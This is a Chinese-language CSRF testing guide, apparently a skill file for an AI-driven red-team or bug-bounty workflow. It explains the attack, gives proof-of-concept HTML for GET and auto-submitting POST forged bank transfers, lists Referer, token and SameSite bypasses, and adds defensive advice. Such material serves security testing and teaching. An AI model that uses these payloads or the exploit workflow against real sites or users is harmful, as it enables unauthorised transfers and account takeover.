# CSRF 漏洞专项

> 基于《基础漏洞csrf挖掘.pdf》内容整理，覆盖CSRF（跨站请求伪造）漏洞的高频利用手法。

---

## 一、CSRF 漏洞原理

### 1.1 核心原理

**CSRF（Cross-Site Request Forgery）**：攻击者诱导已登录目标网站的用户，在不知情的情况下执行恶意操作。

**攻击流程**：
```
[受害者]                          [目标网站]                    [攻击者]
    ↓                                   ↓                                 ↓
  登录目标网站                      验证Cookie，建立会话            准备恶意页面
    ↓                                   ↓                                 ↓
  访问恶意页面                      ← 携带Cookie发起请求        ← 接收响应
    ↓                                   ↓                                 ↓
  浏览器自动发送请求    →         执行操作（转账/改密/...）      ← 攻击成功
```

### 1.2 漏洞条件

1. **用户已登录目标网站**（Cookie有效）
2. **目标网站未校验请求来源**（无Referer校验或无CSRF Token）
3. **敏感操作通过GET/POST请求完成**（如转账、改密、修改邮箱等）

---

## 二、CSRF 漏洞类型

### 2.1 GET 型 CSRF

**漏洞原理**：敏感操作通过 GET 请求完成，攻击者只需构造一个恶意URL或图片标签。

**实战案例（网银转账）**：
```
正常转账请求：
GET /Transfer.php?toBankId=xm&money=500 HTTP/1.1
Cookie: session=xxx

恶意HTML：
<img src="http://www.mybank.com/Transfer.php?toBankId=xm&money=500">
（当李华访问包含此标签的页面时，浏览器会自动发起转账请求）
```

**利用手法**：
1. 构造恶意URL：`http://target.com/transfer?to=xm&amount=5000`
2. 将URL嵌入图片标签：`<img src="恶意URL">`
3. 发送给已登录目标网站的用户
4. 用户访问页面时，自动发起转账请求

### 2.2 POST 型 CSRF

**漏洞原理**：敏感操作通过 POST 请求完成，攻击者需要构造一个自动提交的表单。

**实战案例（网银转账）**：
```
正常转账请求：
POST /Transfer.php HTTP/1.1
Cookie: session=xxx
Content-Type: application/x-www-form-urlencoded

toBankId=xm&money=500

恶意HTML：
<form action="http://www.mybank.com/Transfer.php" method="POST">
    <input type="text" name="toBankId" value="xm">
    <input type="text" name="money" value="500">
</form>
<script>
    document.forms[0].submit();  // 自动提交表单
</script>
```

**利用手法**：
1. 构造恶意HTML页面（包含自动提交的表单）
2. 发送给已登录目标网站的用户
3. 用户访问页面时，表单自动提交，发起转账请求

---

## 三、CSRF 漏洞挖掘技巧

### 3.1 信息收集

**目标**：找到敏感操作的功能点（转账、改密、修改邮箱、添加管理员等）

**常见敏感功能点**：
| 功能点 | 请求类型 | 危害等级 |
|--------|----------|----------|
| 转账 | GET/POST | 高危 |
| 修改密码 | POST | 高危 |
| 修改邮箱 | POST | 高危 |
| 添加管理员 | POST | 高危 |
| 删除文章 | GET | 中危 |
| 修改个人资料 | POST | 低危 |

### 3.2 漏洞测试

**步骤1：抓取敏感操作的请求包**
```
使用Burp Suite抓取修改密码的请求包：
POST /api/changePassword HTTP/1.1
Cookie: session=xxx
Content-Type: application/json

{"oldPassword": "123456", "newPassword": "Test123!"}
```

**步骤2：检查是否有CSRF防护**
```
检查项：
1. Referer 校验：请求包中是否有 Referer 字段？服务端是否校验 Referer？
2. CSRF Token：请求包中是否有 csrf_token、_token 等字段？
3. SameSite Cookie：Cookie 中是否设置了 SameSite 属性？
4. Custom Header：前端是否在请求头中添加了自定义字段（如 X-Requested-With）？
```

**步骤3：构造POC并测试**
```
1. 删除 Referer 字段，重放请求 → 如果成功，说明未校验 Referer
2. 删除 CSRF Token 字段，重放请求 → 如果成功，说明未校验 Token
3. 使用另一个浏览器（未登录）发起请求 → 如果成功，说明未校验 Cookie
```

---

## 四、CSRF 绕过技巧

### 4.1 Referer 校验绕过

**场景**：服务端校验 Referer 字段，但校验不严格。

**绕过手法**：
```
原始请求：
GET /Transfer.php?toBankId=xm&money=500 HTTP/1.1
Referer: https://www.mybank.com/

绕过尝试1：删除 Referer 字段
结果：如果成功，说明服务端未严格校验 Referer

绕过尝试2：修改 Referer 为其他域名
Referer: https://www.evil.com/
结果：如果成功，说明服务端未校验 Referer 的域名

绕过尝试3：修改 Referer 包含目标域名
Referer: https://www.evil.com/?u=https://www.mybank.com/
结果：如果成功，说明服务端只校验 Referer 中是否包含目标域名字符串
```

### 4.2 CSRF Token 绕过

**场景**：服务端校验 CSRF Token，但Token生成逻辑有缺陷。

**绕过手法**：
```
1. Token 硬编码：Token 是固定的（如 "token123"），所有用户相同
2. Token 在 Cookie 中：Token 存储在 Cookie 中，攻击者可以构造 POC 让浏览器自动携带
3. Token 未绑定用户：Token 未与用户会话绑定，攻击者可以注册账号获取 Token，然后用于攻击其他用户
4. Token 可预测：Token 生成逻辑简单（如 md5(timestamp)），攻击者可以预测
```

### 4.3 SameSite Cookie 绕过

**场景**：Cookie 设置了 SameSite=Lax 或 Strict，但存在其他漏洞可以绕过。

**绕过手法**：
```
1. 寻找 GET 型敏感操作：SameSite=Lax 允许顶级导航的 GET 请求携带 Cookie
2. 寻找开放重定向漏洞：先通过开放重定向跳转到目标网站，再发起 CSRF 请求
3. 寻找 XSS 漏洞：通过 XSS 窃取 Cookie，然后构造请求
```

---

## 五、Cookie 属性安全

### 5.1 Secure 属性

**作用**：设置 Secure 属性的 Cookie，只在 HTTPS 连接中发送。

**风险**：如果 Cookie 未设置 Secure 属性，浏览器会在 HTTP 连接中发送 Cookie，容易被中间人攻击窃取。

**检测手法**：
```
使用 Burp Suite 抓取请求包，观察 Cookie 中是否有 Secure 属性：
GET /index HTTP/1.1
Cookie: session=xxx; secure
```

### 5.2 HttpOnly 属性

**作用**：设置 HttpOnly 属性的 Cookie，无法通过 JavaScript 读取。

**风险**：如果 Cookie 未设置 HttpOnly 属性，攻击者可以通过 XSS 漏洞窃取 Cookie。

**检测手法**：
```
在浏览器控制台执行：
document.cookie
如果可以读取 Cookie，说明未设置 HttpOnly 属性
```

### 5.3 Expires 和 Max-Age 属性

**作用**：设置 Cookie 的过期时间。

**风险**：如果 Cookie 未设置过期时间，浏览器关闭后 Cookie 失效（会话 Cookie）。如果设置了过长的过期时间，增加了 Cookie 被窃取的风险。

---

## 六、CSRF 防御建议

### 6.1 服务端防护

1. **CSRF Token**：每个表单/请求生成一个随机 Token，服务端校验 Token 的有效性。
2. **Referer 校验**：校验请求来源是否为目标网站。
3. **SameSite Cookie**：设置 Cookie 的 SameSite 属性为 Strict 或 Lax。
4. **自定义请求头**：前端在请求头中添加自定义字段（如 X-Requested-With: XMLHttpRequest），服务端校验。
5. **二次确认**：敏感操作（如转账、改密）需要用户输入密码或验证码。

### 6.2 客户端防护

1. **禁用第三方Cookie**：浏览器设置中禁用第三方Cookie。
2. **退出登录**：使用完网站后及时退出登录，删除Cookie。

---

## 七、与其他 Skill 的协同

### 7.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **api-tester** | CSRF 接口测试 | 测试 /api/changePassword、/api/transfer 等接口 |
| **js-reverse-mcp** | 前端 JS 中查找 CSRF Token 生成逻辑 | 在 JS 文件中搜索 csrf_token、_token 等关键词 |
| **pentest-workflow** | 作为 Phase 2 的测试项 | 在测试阶段，优先测试 CSRF 漏洞 |
| **memory** | CSRF 绕过技巧录入 | 发现新的 CSRF 绕过手法，录入 `08_logic/` |

### 7.2 典型工作流

```
[目标：某教育SRC密码修改功能]

Step 1：信息收集
    ↓
    找到密码修改功能点
    ↓
    抓取修改密码的请求包

Step 2：漏洞测试
    ↓
    检查是否有 CSRF Token
    ↓
    检查是否校验 Referer
    ↓
    删除 CSRF Token，重放请求
    ↓
    删除 Referer，重放请求

Step 3：漏洞利用
    ↓
    构造恶意 HTML 页面
    ↓
    发送给已登录目标网站的用户
    ↓
    用户访问页面，自动发起密码修改请求

Step 4：报告编写
    ↓
    归档至 work-space/[目标]/findings/
```

---

## 八、实战技巧总结

### 8.1 高效挖掘流程

```
1. 注册账号，登录目标网站
2. 找到敏感操作的功能点（转账、改密、修改邮箱、添加管理员等）
3. 抓取敏感操作的请求包
4. 检查是否有 CSRF 防护（CSRF Token、Referer 校验、SameSite Cookie）
5. 尝试绕过 CSRF 防护（删除 Token、删除 Referer、修改 Referer）
6. 构造 POC 并测试
7. 如果成功，编写报告并提交
8. 如果失败，换下一个功能点
```

### 8.2 高频漏洞类型速查

| 漏洞类型 | 测试难度 | 赏金 | 出现频率 |
|----------|----------|------|----------|
| GET 型 CSRF | ⭐⭐ | 中危 50-500元 | ⭐⭐⭐ |
| POST 型 CSRF | ⭐⭐⭐ | 中危 50-500元 | ⭐⭐⭐ |
| CSRF 绕过（Referer） | ⭐⭐⭐ | 中危 50-500元 | ⭐⭐ |
| CSRF 绕过（Token） | ⭐⭐⭐⭐ | 中危 50-500元 | ⭐⭐ |
| Cookie 属性安全 | ⭐ | 低危 50元 | ⭐⭐⭐ |

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System（基于《基础漏洞csrf挖掘.pdf》内容）  
**状态**：✅ 已完成
